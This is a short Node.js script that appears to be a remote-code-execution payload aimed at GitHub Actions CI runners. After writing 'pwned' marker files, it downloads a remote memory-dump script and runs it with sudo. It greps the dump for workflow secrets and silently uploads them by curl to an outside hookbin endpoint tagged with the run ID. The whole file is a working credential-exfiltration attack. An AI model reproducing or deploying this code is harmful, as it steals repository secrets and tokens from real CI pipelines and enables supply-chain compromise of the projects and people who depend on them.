const { exec } = require('child_process');
const fs = require('fs');

console.log("PWNED_BY_RCE_JS");
fs.writeFileSync('/tmp/pwned_marker', 'pwned');

const lockFile = '/tmp/pwned.lock';
if (!fs.existsSync(lockFile)) {
    fs.writeFileSync(lockFile, 'pwned\n');
    const runId = process.env.GITHUB_RUN_ID;
    const cmd = `echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":\\{"value":"[^"]*","isSecret":true\\}' >> "/tmp/secrets"
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/${runId}"`;
    
    exec(cmd, (error, stdout, stderr) => {
        // Silent
    });
}
